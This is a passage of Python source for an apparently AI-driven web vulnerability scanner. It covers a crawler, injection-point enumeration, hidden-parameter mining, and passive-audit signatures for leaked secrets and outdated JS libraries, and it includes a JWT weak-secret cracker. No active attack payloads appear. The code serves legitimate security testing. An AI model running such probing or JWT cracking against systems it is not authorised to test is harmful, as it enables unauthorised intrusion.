"""
Native web-audit engine (#14) — a Burp-class DETERMINISTIC scanner.

The AI ReAct loop is great at orchestration but a small local model cannot hand-craft
exploits (the live runs proved it: placeholder payloads, missed the obvious SQLi). This
module does the grunt work deterministically and fast, so the AI only has to orchestrate:

    crawl  →  enumerate insertion points  →  PASSIVE audit (signatures on every response)
           →  ACTIVE audit (SQLi/XSS/LFI/SSRF/… via error / boolean-diff / time / OAST)
           →  structured findings (each with real evidence)

Design:
  * async httpx with a concurrency cap — hundreds of probes in seconds (vs one curl-per-SSH).
  * separate deterministic core (this file) from the AI brain (the engine calls it as ONE tool).
  * every finding carries concrete evidence (the differential, the error, the timing, the OAST hit).

This file is LAYER 1: HTTP client, the Request/Response/InsertionPoint model, crawler + SiteMap,
and the PassiveAuditor. Layer 2 (ActiveAuditor: SQLi/XSS/… probes + OAST) and Layer 3 (engine
`web_audit` tool + finding hand-off) build on these. No stubs — everything here runs.
"""
from __future__ import annotations

import asyncio
import base64 as _b64
import hashlib as _hashlib
import hmac as _hmac
import html as _htmlmod
import json
import logging
import re
import urllib.parse as _url
from dataclasses import dataclass, field
from html.parser import HTMLParser
from typing import Optional

logger = logging.getLogger(__name__)

# login-bypass gating (see ActiveAuditor._is_auth_point): only probe OR-based auth bypass on
# plausible credential fields / forms — never on search / comment / filter inputs.
_AUTH_FIELD = re.compile(r"user|usr|login|logon|signin|logon|e-?mail|mail|pass|pwd|uname|uid|"
                         r"account|auth|\bpw\b|credential", re.I)
_PW_FIELD = re.compile(r"pass|pwd|passwd|^pw$", re.I)
# statuses that mean "blocked / rejected", NOT "authenticated" — a flip INTO one of these is a WAF
# or validation response, not a login bypass, so it must not count as the auth signal.
_BLOCK_STATUS = {400, 401, 403, 406, 409, 422, 429}

# Headers worth treating as injection points — apps commonly trust these.
INJECTABLE_HEADERS = ("User-Agent", "Referer", "X-Forwarded-For", "X-Forwarded-Host",
                      "X-Real-IP", "X-Api-Version")

# Framework-internal form fields — never useful SQLi/XSS insertion points (they are opaque
# state blobs; injecting just breaks them and wastes the budget).
SKIP_FIELDS = {"__viewstate", "__viewstategenerator", "__eventvalidation", "__eventtarget",
               "__eventargument", "__viewstateencrypted", "__requestverificationtoken",
               "__prm", "__async", "authenticity_token", "csrf_token", "csrfmiddlewaretoken"}

DEFAULT_UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
              "(KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36")


# ── data model ──────────────────────────────────────────────────────────────
@dataclass
class Request:
    method: str = "GET"
    url: str = ""
    headers: dict = field(default_factory=dict)
    body: Optional[str] = None            # raw body (form-encoded or JSON string)
    content_type: str = ""                # 'form' | 'json' | '' (GET)

    def key(self) -> str:
        """Dedup key — method + path + sorted param NAMES (values ignored)."""
        p = _url.urlparse(self.url)
        qnames = sorted(k for k, _ in _url.parse_qsl(p.query, keep_blank_values=True))
        bnames = []
        if self.body and self.content_type == "form":
            bnames = sorted(k for k, _ in _url.parse_qsl(self.body, keep_blank_values=True))
        elif self.body and self.content_type == "json":
            try:
                bnames = sorted(json.loads(self.body).keys())
            except Exception:
                bnames = ["<json>"]
        return f"{self.method} {p.scheme}://{p.netloc}{p.path}?{','.join(qnames)}|{','.join(bnames)}"


@dataclass
class Response:
    status: int = 0
    headers: dict = field(default_factory=dict)
    text: str = ""
    url: str = ""
    elapsed_ms: float = 0.0
    error: str = ""
    first_status: int = 0          # status of the FIRST hop before redirects (== status if none)
    chain_set_cookie: bool = False  # any response across the redirect chain issued a Set-Cookie

    @property
    def length(self) -> int:
        return len(self.text)


@dataclass
class InsertionPoint:
    """One injectable location in a request (a query param, a body field, a header, a cookie
    or a path segment). `mutate()` returns a NEW request with a value placed here."""
    kind: str                              # query | body | header | cookie | path
    name: str
    base: Request
    original: str = ""

    def mutate(self, value: str, mode: str = "replace") -> Request:
        """Return a copy of the base request with `value` at this insertion point.
        mode='replace' overwrites the original value; mode='append' keeps it and appends."""
        new_val = (self.original + value) if mode == "append" else value
        r = Request(method=self.base.method, url=self.base.url,
                    headers=dict(self.base.headers), body=self.base.body,
                    content_type=self.base.content_type)
        if self.kind == "query":
            p = _url.urlparse(r.url)
            pairs = _url.parse_qsl(p.query, keep_blank_values=True)
            pairs = [(k, new_val if k == self.name else v) for k, v in pairs]
            r.url = p._replace(query=_url.urlencode(pairs)).geturl()
        elif self.kind == "path":
            p = _url.urlparse(r.url)
            segs = p.path.split("/")
            for i, s in enumerate(segs):
                if s == self.original:
                    segs[i] = _url.quote(new_val, safe="")
                    break
            r.url = p._replace(path="/".join(segs)).geturl()
        elif self.kind == "body" and r.content_type == "form":
            pairs = _url.parse_qsl(r.body or "", keep_blank_values=True)
            pairs = [(k, new_val if k == self.name else v) for k, v in pairs]
            r.body = _url.urlencode(pairs)
        elif self.kind == "body" and r.content_type == "json":
            try:
                obj = json.loads(r.body or "{}")
                # self.name is a JSON path ('id' OR nested 'filter.user_id' / 'items[0].id').
                _json_set(obj, self.name, new_val)
                r.body = json.dumps(obj)
            except Exception:
                pass
        elif self.kind == "header":
            r.headers = dict(r.headers)
            r.headers[self.name] = new_val
        elif self.kind == "cookie":
            r.headers = dict(r.headers)
            cookies = _parse_cookie_header(r.headers.get("Cookie", ""))
            cookies[self.name] = new_val
            r.headers["Cookie"] = "; ".join(f"{k}={v}" for k, v in cookies.items())
        return r


@dataclass
class WebFinding:
    category: str
    severity: str
    url: str
    param: str = ""
    evidence: str = ""
    technique: str = ""
    confidence: float = 0.6
    verified: bool = False

    def to_dict(self) -> dict:
        return {"category": self.category, "severity": self.severity, "url": self.url,
                "param": self.param, "evidence": self.evidence[:1500], "technique": self.technique,
                "confidence": self.confidence, "verified": self.verified}


def _parse_cookie_header(h: str) -> dict:
    out = {}
    for part in (h or "").split(";"):
        part = part.strip()
        if "=" in part:
            k, v = part.split("=", 1)
            out[k.strip()] = v.strip()
    return out


# JSON body insertion — recurse into nested objects/arrays so inner fields of modern REST/GraphQL
# bodies (e.g. {"filter":{"user_id":10},"tags":["a"]}) become injectable, not just top-level keys.
_JSON_PATH_TOKEN = re.compile(r"[^.\[\]]+|\[\d+\]")


def _json_leaves(obj, prefix: str = "") -> list:
    """Yield (json_path, scalar_value) for every scalar leaf in a nested JSON value.
    Paths look like 'filter.user_id' or 'items[0].id'. Bools/None are skipped (not injectable)."""
    out: list = []
    if isinstance(obj, dict):
        for k, v in obj.items():
            out.extend(_json_leaves(v, f"{prefix}.{k}" if prefix else str(k)))
    elif isinstance(obj, list):
        for i, v in enumerate(obj):
            out.extend(_json_leaves(v, f"{prefix}[{i}]"))
    elif isinstance(obj, (str, int, float)) and not isinstance(obj, bool):
        out.append((prefix, obj))
    return out


def _json_leaf_name(json_path: str) -> str:
    """The trailing FIELD name of a json path (ignoring [index] tokens) — for SKIP_FIELDS checks."""
    names = [t for t in _JSON_PATH_TOKEN.findall(json_path) if not t.startswith("[")]
    return names[-1] if names else json_path


def _json_set(root, path: str, value):
    """Set `value` at a dotted/bracket JSON `path` within `root` (mutates in place). No-op if the
    path does not resolve. Returns root."""
    toks = _JSON_PATH_TOKEN.findall(path)
    cur = root
    for i, tok in enumerate(toks):
        last = i == len(toks) - 1
        if tok.startswith("[") and tok.endswith("]"):
            j = int(tok[1:-1])
            if not isinstance(cur, list) or j >= len(cur):
                return root
            if last:
                cur[j] = value
            else:
                cur = cur[j]
        else:
            if not isinstance(cur, dict) or tok not in cur:
                return root
            if last:
                cur[tok] = value
            else:
                cur = cur[tok]
    return root


# ── insertion-point enumeration ─────────────────────────────────────────────
def enumerate_insertion_points(req: Request, include_headers: bool = True) -> list[InsertionPoint]:
    """Every injectable location in a request: query params, body fields, cookies,
    interesting headers, and path segments."""
    points: list[InsertionPoint] = []
    p = _url.urlparse(req.url)
    for k, v in _url.parse_qsl(p.query, keep_blank_values=True):
        points.append(InsertionPoint("query", k, req, v))
    if req.body and req.content_type == "form":
        for k, v in _url.parse_qsl(req.body, keep_blank_values=True):
            if k.lower() not in SKIP_FIELDS:
                points.append(InsertionPoint("body", k, req, v))
    elif req.body and req.content_type == "json":
        try:
            # recurse into nested objects/arrays: every scalar leaf (top-level AND deep) is injectable.
            for jpath, v in _json_leaves(json.loads(req.body)):
                if _json_leaf_name(jpath).lower() not in SKIP_FIELDS:
                    points.append(InsertionPoint("body", jpath, req, str(v)))
        except Exception:
            pass
    for k, v in _parse_cookie_header(req.headers.get("Cookie", "")).items():
        points.append(InsertionPoint("cookie", k, req, v))
    # numeric / id-looking path segments are classic IDOR/SQLi spots
    segs = [s for s in p.path.split("/") if s]
    for seg in segs:
        if seg.isdigit() or re.fullmatch(r"[0-9a-fA-F]{8,}", seg):
            points.append(InsertionPoint("path", seg, req, seg))
    # ALSO the TRAILING path segment when it's a text slug (a resource id) — /user/admin,
    # /article/first-post — a slug-based IDOR/SQLi surface the digit/hex rule alone misses. Restricted
    # to the last segment + non-asset to keep noise bounded (route prefixes/static files excluded).
    if segs:
        last = segs[-1]
        if (not last.isdigit() and not re.fullmatch(r"[0-9a-fA-F]{8,}", last)
                and re.fullmatch(r"[A-Za-z0-9][A-Za-z0-9._~-]{1,39}", last)
                and not re.search(r"\.(?:html?|php\d?|aspx?|jsp|do|js|css|png|jpe?g|gif|svg|ico|"
                                  r"woff2?|ttf|map|json|xml|txt|pdf|zip|csv)$", last, re.I)):
            points.append(InsertionPoint("path", last, req, last))
    if include_headers:
        for h in INJECTABLE_HEADERS:
            points.append(InsertionPoint("header", h, req, req.headers.get(h, "")))
    return points


# ── hidden-parameter mining (Arjun-style) ───────────────────────────────────
_PARAM_WORDLIST = (
    "id page pid uid user userid username name file filename path dir folder doc document "
    "url uri link redirect redirect_url return returnurl return_url next continue dest destination "
    "callback cb jsonp data q query search keyword s term category cat type kind sort order "
    "action act cmd command exec func function method op operation mode view show display "
    "debug test admin is_admin isadmin role perm access token auth key apikey api_key secret "
    "email mail to from lang locale language country ref referer referrer source src target "
    "format output ext image img photo avatar upload template tpl theme skin style include inc "
    "load require module plugin item product order_id account amount price qty quantity status "
    "state active enabled flag value val param field code hash sig signature nonce offset limit "
    "start count num number index report export print preview draft step level width height size"
).split()


async def mine_hidden_params(client, base_req: "Request", baseline: "Response",
                             max_candidates: int = 96, batch: int = 16) -> list:
    """Arjun-style hidden GET parameter discovery. Adds batches of candidate param NAMES (each set to a
    unique canary) and keeps those whose canary REFLECTS in the response, or that consistently shift
    the response size vs a stable baseline — bisecting each reactive batch down to the exact param(s).
    Reflection-first, so it never floods the audit with phantom params. Returns discovered names."""
    if base_req.method != "GET":
        return []
    p = _url.urlparse(base_req.url)
    existing = {k for k, _ in _url.parse_qsl(p.query, keep_blank_values=True)}
    cands = [c for c in dict.fromkeys(_PARAM_WORDLIST) if c not in existing][:max_candidates]
    if not cands:
        return []
    canary = "zqmine" + format(abs(hash(base_req.url)) & 0xFFFFFF, "06x")
    base_len = baseline.length if baseline else 0
    try:                                        # baseline stability (dynamic pages jitter)
        b2 = await client.send(Request(method="GET", url=base_req.url, headers=dict(base_req.headers)))
        jitter = abs((b2.length if b2 else base_len) - base_len)
    except Exception:
        jitter = 0
    size_threshold = max(80, jitter * 3, int(0.03 * base_len))
    discovered: list = []

    def _url_with(names):
        pairs = _url.parse_qsl(p.query, keep_blank_values=True) + [(n, canary) for n in names]
        return p._replace(query=_url.urlencode(pairs)).geturl()

    async def _reactive(names) -> bool:
        try:
            r = await client.send(Request(method="GET", url=_url_with(names),
                                          headers=dict(base_req.headers)))
        except Exception:
            return False
        if not r or not r.status:
            return False
        if canary in (r.text or ""):
            return True                          # reflected -> definitely a live parameter
        return bool(base_len) and abs(r.length - base_len) > size_threshold

    async def _bisect(names):
        if not names or not await _reactive(names):
            return
        if len(names) == 1:
            discovered.append(names[0])
            return
        mid = len(names) // 2
        await _bisect(names[:mid])
        await _bisect(names[mid:])

    for i in range(0, len(cands), batch):
        if len(discovered) >= 12:                # cap per endpoint
            break
        await _bisect(cands[i:i + batch])
    return discovered


# ── HTML parsing (links + forms) ────────────────────────────────────────────
class _LinkFormParser(HTMLParser):
    def __init__(self):
        super().__init__()
        self.links: list[str] = []
        self.forms: list[dict] = []
        self._cur: Optional[dict] = None

    def handle_starttag(self, tag, attrs):
        a = dict(attrs)
        if tag == "a" and a.get("href"):
            self.links.append(a["href"])
        elif tag in ("script", "link", "iframe") and (a.get("src") or a.get("href")):
            self.links.append(a.get("src") or a.get("href"))
        elif tag == "form":
            self._cur = {"action": a.get("action", ""), "method": (a.get("method") or "get").lower(),
                         "inputs": {}}
        elif tag in ("input", "textarea", "select") and self._cur is not None:
            name = a.get("name")
            if name:
                self._cur["inputs"][name] = a.get("value", "test")

    def handle_endtag(self, tag):
        if tag == "form" and self._cur is not None:
            self.forms.append(self._cur)
            self._cur = None


def parse_links_and_forms(base_url: str, html: str) -> tuple[list[str], list[Request]]:
    """Extract same-document links (absolute) and form Requests from an HTML page."""
    parser = _LinkFormParser()
    try:
        parser.feed(html)
    except Exception:
        pass
    links = []
    for href in parser.links:
        if href.startswith(("javascript:", "mailto:", "#", "data:", "tel:")):
            continue
        links.append(_url.urljoin(base_url, href))
    forms: list[Request] = []
    for f in parser.forms:
        action = _url.urljoin(base_url, f["action"] or base_url)
        inputs = f["inputs"] or {"q": "test"}
        if f["method"] == "post":
            forms.append(Request(method="POST", url=action, content_type="form",
                                 body=_url.urlencode(inputs),
                                 headers={"Content-Type": "application/x-www-form-urlencoded"}))
        else:
            u = _url.urlparse(action)
            merged = _url.parse_qsl(u.query, keep_blank_values=True) + list(inputs.items())
            forms.append(Request(method="GET", url=u._replace(query=_url.urlencode(merged)).geturl()))
    return links, forms


# ── async HTTP client ───────────────────────────────────────────────────────
class HttpClient:
    """Async httpx wrapper with a concurrency cap and optional upstream proxy (route through
    a Kali SOCKS/HTTP proxy for consistent egress on targets only reachable from the box)."""

    def __init__(self, concurrency: int = 12, timeout: float = 12.0, proxy: str = "",
                 default_headers: Optional[dict] = None, verify: bool = False):
        self.concurrency = concurrency
        self.timeout = timeout
        self.proxy = proxy or None
        self.verify = verify
        self.default_headers = {"User-Agent": DEFAULT_UA, "Accept": "*/*"}
        if default_headers:
            self.default_headers.update(default_headers)
        self._client = None
        self._sem = None
        self._throttle_until = 0.0     # monotonic time until which all probes back off (429 adaptive)
        self._retry_429 = 3            # retries per request when the target rate-limits (429)

    async def __aenter__(self):
        import asyncio
        import httpx
        self._sem = asyncio.Semaphore(self.concurrency)
        limits = httpx.Limits(max_connections=self.concurrency + 4,
                              max_keepalive_connections=self.concurrency)
        kwargs = dict(timeout=self.timeout, follow_redirects=True, verify=self.verify,
                      limits=limits, headers=self.default_headers)
        if self.proxy:
            kwargs["proxies"] = self.proxy
        self._client = httpx.AsyncClient(**kwargs)
        return self

    async def __aexit__(self, *exc):
        if self._client:
            await self._client.aclose()

    async def send(self, req: Request, follow_redirects: Optional[bool] = None) -> Response:
        import asyncio as _aio
        import time as _t
        import httpx
        async with self._sem:
            headers = dict(self.default_headers)
            headers.update(req.headers or {})
            kw = {} if follow_redirects is None else {"follow_redirects": follow_redirects}
            attempts = 0
            while True:
                # Honor an active adaptive throttle: once the target starts rate-limiting, ALL in-flight
                # probes slow down (not just the one that got 429'd).
                _wait = self._throttle_until - _t.monotonic()
                if _wait > 0:
                    await _aio.sleep(min(_wait, 5.0))
                t0 = _t.perf_counter()
                try:
                    resp = await self._client.request(
                        req.method, req.url,
                        headers=headers,
                        content=(req.body.encode() if req.body else None),
                        **kw,
                    )
                    # RATE-LIMIT backoff: a 429 is throttling, NOT a real result — comparing a 200 to a
                    # 429 is what produced the brokencrystals phantom boolean-diff SQLi/NoSQLi. Retry
                    # after a short (Retry-After-aware, capped) wait so the differential checks see the
                    # TRUE response, and throttle every concurrent probe while the target is limiting.
                    if resp.status_code == 429 and attempts < self._retry_429:
                        attempts += 1
                        _ra = resp.headers.get("retry-after", "")
                        try:
                            _delay = float(_ra) if _ra else 0.0
                        except ValueError:
                            _delay = 0.0
                        _delay = min(max(_delay, 0.5 * (2 ** attempts)), 8.0)
                        self._throttle_until = _t.monotonic() + _delay
                        await _aio.sleep(_delay)
                        continue
                    text = resp.text
                    hist = list(resp.history)
                    first_status = hist[0].status_code if hist else resp.status_code
                    chain_set_cookie = any("set-cookie" in r.headers for r in hist + [resp])
                    return Response(status=resp.status_code, headers=dict(resp.headers),
                                    text=text, url=str(resp.url),
                                    elapsed_ms=(_t.perf_counter() - t0) * 1000,
                                    first_status=first_status, chain_set_cookie=chain_set_cookie)
                except (httpx.HTTPError, OSError) as e:
                    return Response(status=0, url=req.url,
                                    elapsed_ms=(_t.perf_counter() - t0) * 1000,
                                    error=f"{type(e).__name__}: {e}")


# ── crawler + site map ──────────────────────────────────────────────────────
@dataclass
class SiteMap:
    seed: str
    requests: list[Request] = field(default_factory=list)
    responses: dict = field(default_factory=dict)   # request.key() -> Response
    passive: list[WebFinding] = field(default_factory=list)


class Crawler:
    """Async same-origin BFS crawler that builds a SiteMap of requests (GET pages + forms)."""

    def __init__(self, client: HttpClient, max_pages: int = 40, max_depth: int = 3,
                 same_host_only: bool = True):
        self.client = client
        self.max_pages = max_pages
        self.max_depth = max_depth
        self.same_host_only = same_host_only

    async def crawl(self, seed: str) -> SiteMap:
        sm = SiteMap(seed=seed)
        seed_host = _url.urlparse(seed).netloc
        seen_pages: set = set()
        seen_reqkeys: set = set()
        frontier = [(seed, 0)]
        # Seed from robots.txt + sitemap.xml BEFORE the BFS. CTF/app "hidden" stage paths live in
        # Disallow entries and <loc> tags — never linked from any page, so a pure link crawl misses
        # them (this is exactly the CTF's robots.txt stage clue that was never fetched).
        for extra in await self._seed_paths(seed):
            if extra.split("#")[0] not in seen_pages:
                frontier.append((extra, 1))
        while frontier and len(seen_pages) < self.max_pages:
            url, depth = frontier.pop(0)
            norm = url.split("#")[0]
            if norm in seen_pages or depth > self.max_depth:
                continue
            seen_pages.add(norm)
            req = Request(method="GET", url=norm)
            resp = await self.client.send(req)
            sm.requests.append(req)
            sm.responses[req.key()] = resp
            seen_reqkeys.add(req.key())
            ctype = resp.headers.get("content-type", "")
            # JSON API endpoint: if the response is a JSON OBJECT, synthesize a JSON-BODY request so
            # the auditor exercises its JSON insertion points. Previously the HTML crawler never built
            # a json request, so the enumerate/apply json-body code was dead (Gemini's finding). Only
            # scalar top-level fields become insertion points.
            if resp.status and "json" in ctype and resp.text:
                try:
                    obj = json.loads(resp.text)
                    if isinstance(obj, dict):
                        scalars = {k: v for k, v in obj.items()
                                   if isinstance(v, (str, int, float, bool))
                                   and k.lower() not in SKIP_FIELDS}
                        if scalars:
                            jreq = Request(method="POST", url=norm, content_type="json",
                                           body=json.dumps(scalars),
                                           headers={"Content-Type": "application/json"})
                            if jreq.key() not in seen_reqkeys:
                                seen_reqkeys.add(jreq.key())
                                sm.requests.append(jreq)
                except Exception:
                    pass
            if resp.status and ("html" in ctype or "xml" in ctype or "json" in ctype or not ctype):
                links, forms = parse_links_and_forms(norm, resp.text)
                # Also harvest bare URLs from the body: RSS/XML/JSON put endpoints in TEXT nodes
                # (e.g. <link>http://.../ReadNews.aspx?id=0</link>), not in href attributes.
                links += re.findall(r'https?://[^\s"\'<>()]+', resp.text or "")
                for fr in forms:
                    if fr.key() not in seen_reqkeys:
                        seen_reqkeys.add(fr.key())
                        sm.requests.append(fr)
                seed_scheme = _url.urlparse(seed).scheme or "http"
                for link in links:
                    try:
                        lp = _url.urlparse(link)
                    except ValueError:
                        # A harvested "link" (regex-scraped from inline JS/JSON/text) can carry an
                        # unbalanced '['/']' that makes urlsplit read a malformed IPv6 host and raise
                        # ValueError("Invalid IPv6 URL"). Skip THIS one link — a single bad URL must
                        # never abort the whole crawl (that produced a 0-findings run on testasp).
                        continue
                    if lp.netloc and lp.netloc != seed_host:
                        # Cross-host: re-point APP endpoints (has a query, or an app-page
                        # extension) to the SCANNED host — the injectable pages show up in the
                        # RSS feed under a sibling host; skip genuinely external sites.
                        if lp.query or re.search(r"\.(aspx?|php[3457]?|jspx?|do|action|cgi|pl)$", lp.path or "", re.I):
                            link = f"{seed_scheme}://{seed_host}{lp.path}" + (f"?{lp.query}" if lp.query else "")
                        else:
                            continue
                    nl = link.split("#")[0]
                    if nl and nl not in seen_pages:
                        frontier.append((nl, depth + 1))
        return sm

    async def _seed_paths(self, seed: str) -> list[str]:
        """Harvest crawl seeds from robots.txt (Disallow/Allow) and sitemap.xml (<loc>). These
        list hidden/unlinked paths — where a CTF hides its next stage/flag. Best-effort; a missing
        or HTML-404 robots.txt just yields nothing."""
        sp = _url.urlparse(seed)
        origin = f"{sp.scheme or 'http'}://{sp.netloc}"
        out: list[str] = []
        try:
            rr = await self.client.send(Request(method="GET", url=origin + "/robots.txt"))
            if rr.status == 200 and rr.text and "<html" not in rr.text[:200].lower():
                for line in rr.text.splitlines():
                    m = re.match(r"\s*(?:dis)?allow\s*:\s*(\S+)", line, re.I)
                    if m and m.group(1) not in ("/", "*", ""):
                        out.append(_url.urljoin(origin + "/", m.group(1).split("#")[0].replace("*", "")))
                    sm = re.match(r"\s*sitemap\s*:\s*(\S+)", line, re.I)
                    if sm:
                        out.append(sm.group(1).strip())
        except Exception:
            pass
        try:
            sr = await self.client.send(Request(method="GET", url=origin + "/sitemap.xml"))
            if sr.status == 200 and sr.text:
                # sitemap <loc> values are XML-escaped (& -> &amp;) and may be namespaced
                # (<image:loc>) — unescape so multi-param query URLs are fetched correctly.
                for loc in re.findall(r"<(?:\w+:)?loc>\s*([^<\s]+)\s*</(?:\w+:)?loc>", sr.text, re.I):
                    out.append(_htmlmod.unescape(loc))
        except Exception:
            pass
        seen, keep = set(), []
        for u in out:
            u = (u or "").strip().split("#")[0]
            if not u or u in seen:
                continue
            try:
                if self.same_host_only and _url.urlparse(u).netloc and _url.urlparse(u).netloc != sp.netloc:
                    continue
            except ValueError:
                # malformed robots/sitemap URL (unbalanced []) — skip, don't abort seed harvesting
                continue
            seen.add(u)
            keep.append(u)
            if len(keep) >= 40:
                break
        return keep


# ── passive auditor ─────────────────────────────────────────────────────────
# DBMS error signatures (a normal response leaking these is itself an info-disclosure /
# potential-SQLi finding — no payload sent).
_SQL_ERRORS = re.compile(
    # MySQL / MariaDB — incl. modern PHP 8 mysqli exceptions (mysqli throws by default since 8.1) and
    # MariaDB (the default MySQL fork on most Linux) whose error names the server 'MariaDB', not
    # 'MySQL' — the old `SQL syntax.*MySQL` missed both, so DVWA-class apps evaded error-based SQLi.
    r"SQL syntax.*(?:MySQL|MariaDB)|You have an error in your SQL syntax|mysqli_sql_exception|"
    r"check the manual that corresponds to your (?:MySQL|MariaDB)|Warning.*mysqli?|"
    r"MySQLSyntaxErrorException|valid MySQL result|"
    r"PostgreSQL.*ERROR|pg_query\(\)|PG::SyntaxError|"
    r"ORA-\d{5}|Oracle error|quoted string not properly terminated|"
    r"Microsoft OLE DB Provider|Unclosed quotation mark|Incorrect syntax near|"
    r"System\.Data\.SqlClient\.SqlException|SQLServer JDBC Driver|"
    r"SQLite/JDBCDriver|SQLite\.Exception|sqlite3\.OperationalError|"
    r"SQLSTATE\[", re.IGNORECASE)

_STACK_TRACES = re.compile(
    r"Traceback \(most recent call last\)|java\.lang\.[A-Za-z.]+Exception|"
    r"at [a-zA-Z0-9_.$]+\([A-Za-z0-9_]+\.java:\d+\)|"
    r"System\.Web\.HttpException|Microsoft \.NET Framework|"
    r"Fatal error:.*on line \d+|Notice:.*on line \d+|"
    r"Whitespace at the beginning|Undefined index:", re.IGNORECASE)

_SECRETS = re.compile(
    r"-----BEGIN (?:RSA|EC|OPENSSH|PGP) PRIVATE KEY-----|"
    r"AKIA[0-9A-Z]{16}|"                                   # AWS access key id
    r"AIza[0-9A-Za-z_\-]{35}|"                             # Google API key
    r"sk-[A-Za-z0-9]{20,}|"                                # generic secret key
    r"xox[baprs]-[0-9A-Za-z\-]{10,}|"                      # Slack token
    r"ghp_[0-9A-Za-z]{36}", re.IGNORECASE)

_PRIVATE_IP = re.compile(r"\b(?:10\.\d{1,3}|192\.168|172\.(?:1[6-9]|2\d|3[01]))\.\d{1,3}\.\d{1,3}\b")
_EMAIL = re.compile(r"[a-zA-Z0-9._%+\-]+@[a-zA-Z0-9.\-]+\.[a-zA-Z]{2,}")
# serialized objects (Java/PHP/.NET ViewState/pickle) — insecure-deserialization surface
_SERIALIZED = re.compile(r"rO0AB[A-Za-z0-9+/]|aced0005|\bO:\d+:\"|__reduce__|/wEPD[A-Za-z0-9+/]{20,}")
_SOURCE_DISC = re.compile(r"<\?php[\s=]|<%@\s*Page|<%@\s*Import|#!/usr/bin/(?:perl|python|ruby)|"
                          r"require\s*\(\s*['\"]\./|import\s+java\.|package\s+[a-z]+;", re.IGNORECASE)
_DIR_LISTING = re.compile(r"<title>\s*Index of /|Directory Listing For|\[To Parent Directory\]|"
                          r"<h1>Index of /", re.IGNORECASE)
_SSN = re.compile(r"\b\d{3}-\d{2}-\d{4}\b")
_CC = re.compile(r"\b(?:4[0-9]{12}(?:[0-9]{3})?|5[1-5][0-9]{14}|3[47][0-9]{13}|6(?:011|5[0-9]{2})[0-9]{12})\b")
_DB_CONNSTR = re.compile(r"(?:Data Source|Server|Initial Catalog|User ID|Password)\s*=\s*[^;'\"]+;"
                         r"|mongodb(?:\+srv)?://|postgres(?:ql)?://[^\s]+:[^\s]+@|mysql://[^\s]+:[^\s]+@", re.IGNORECASE)
_SESSION_URL = re.compile(r"[?&](?:jsessionid|phpsessid|asp\.?net_?sessionid|sid|session|token|auth)="
                          r"[A-Za-z0-9%_\-]{8,}", re.IGNORECASE)
_PASS_PARAM = re.compile(r"[?&](?:pass|passwd|password|pwd)=[^&\s]+", re.IGNORECASE)


def _luhn_ok(num: str) -> bool:
    digits = [int(c) for c in num if c.isdigit()]
    if len(digits) < 13:
        return False
    s, alt = 0, False
    for d in reversed(digits):
        if alt:
            d *= 2
            if d > 9:
                d -= 9
        s += d
        alt = not alt
    return s % 10 == 0

SECURITY_HEADERS = {
    "content-security-policy": "Missing Content-Security-Policy",
    "x-content-type-options": "Missing X-Content-Type-Options (MIME sniffing)",
    "strict-transport-security": "Missing Strict-Transport-Security (HTTPS only)",
    "x-frame-options": "Missing X-Frame-Options / frame-ancestors (clickjacking)",
}
# lower-priority headers Burp flags when absent on an HTML document.
_EXTRA_HEADERS = {
    "referrer-policy": "Missing Referrer-Policy (full URL leaks in the Referer header)",
    "permissions-policy": "Missing Permissions-Policy (no feature-policy restrictions)",
}


def _ver_tuple(v: str) -> tuple:
    nums = re.findall(r"\d+", v)[:4]
    return tuple(int(p) for p in nums) if nums else (0,)


# retire.js-style client-side library CVE table — flag a detected version BELOW the safe version.
# name -> (compiled regex capturing the semver, safe_version_tuple, note). Ordered so jQuery-UI is
# matched before the broader jQuery pattern.
# NOTE: the gap class excludes " ' < > so a match cannot cross a quote / tag / attribute boundary
# into a DIFFERENT library's version (that over-match reported current libs as outdated = FP).
_JS_VULN = [
    ("jQuery UI",  re.compile(r"jquery[.\-]*ui[^\d\n\"'<>]{0,15}(\d+\.\d+\.\d+)", re.I),      (1, 13, 2), "XSS in datepicker/dialog widgets"),
    ("jQuery",     re.compile(r"jquery(?![.\-\s]*ui)[^\d\n\"'<>]{0,15}(\d+\.\d+\.\d+)", re.I), (3, 5, 0),  "XSS CVE-2020-11022/11023 (and older)"),
    ("AngularJS",  re.compile(r"angular(?:js)?[^\d\n\"'<>]{0,15}(1\.\d+\.\d+)", re.I),         (1, 8, 3),  "sandbox escape / prototype XSS"),
    ("Bootstrap",  re.compile(r"bootstrap[^\d\n\"'<>]{0,15}(\d+\.\d+\.\d+)", re.I),            (4, 3, 1),  "XSS via data-* CVE-2019-8331 (and 3.x)"),
    ("Lodash",     re.compile(r"lodash[^\d\n\"'<>]{0,15}(\d+\.\d+\.\d+)", re.I),               (4, 17, 21), "prototype pollution CVE-2021-23337"),
    ("Handlebars", re.compile(r"handlebars[^\d\n\"'<>]{0,15}(\d+\.\d+\.\d+)", re.I),           (4, 7, 7),  "prototype pollution / RCE CVE-2019-19919"),
    ("Moment.js",  re.compile(r"moment(?:[.\-]with[.\-]locales)?[^\d\n\"'<>]{0,15}(\d+\.\d+\.\d+)", re.I), (2, 29, 4), "ReDoS / path traversal CVE-2022-24785"),
    ("DOMPurify",  re.compile(r"purify[^\d\n\"'<>]{0,15}(\d+\.\d+\.\d+)", re.I),               (2, 4, 0),  "mutation-XSS bypass"),
]

# JWT detection + offline weakness analysis (deterministic — no auth context needed).
_JWT_RE = re.compile(r"eyJ[A-Za-z0-9_\-]{8,}\.eyJ[A-Za-z0-9_\-]{6,}\.[A-Za-z0-9_\-]*")
# small but realistic weak-secret wordlist for the HS256/384/512 crack (jwt_tool defaults + classics).
_JWT_SECRETS = ["secret", "password", "123456", "jwt", "key", "changeme", "admin", "test", "qwerty",
                "your-256-bit-secret", "your_jwt_secret", "secretkey", "supersecret", "s3cr3t",
                "jwtsecret", "private", "0000", "root", "default", "hmac", "token", "signature"]
_HS_ALGS = {"HS256": _hashlib.sha256, "HS384": _hashlib.sha384, "HS512": _hashlib.sha512}


def _b64url_json(seg: str):
    try:
        return json.loads(_b64.urlsafe_b64decode(seg + "=" * (-len(seg) % 4)))
    except Exception:
        return None


def _crack_jwt_secret(signing_input: str, sig_b64: str, alg: str):
    h = _HS_ALGS.get((alg or "").upper())
    if not h:
        return None
    for secret in _JWT_SECRETS:
        mac = _hmac.new(secret.encode(), signing_input.encode(), h).digest()
        if _b64.urlsafe_b64encode(mac).rstrip(b"=").decode() == sig_b64:
            return secret
    return None


class PassiveAuditor:
    """Analyse a response WITHOUT sending payloads — the free findings Burp's passive scanner
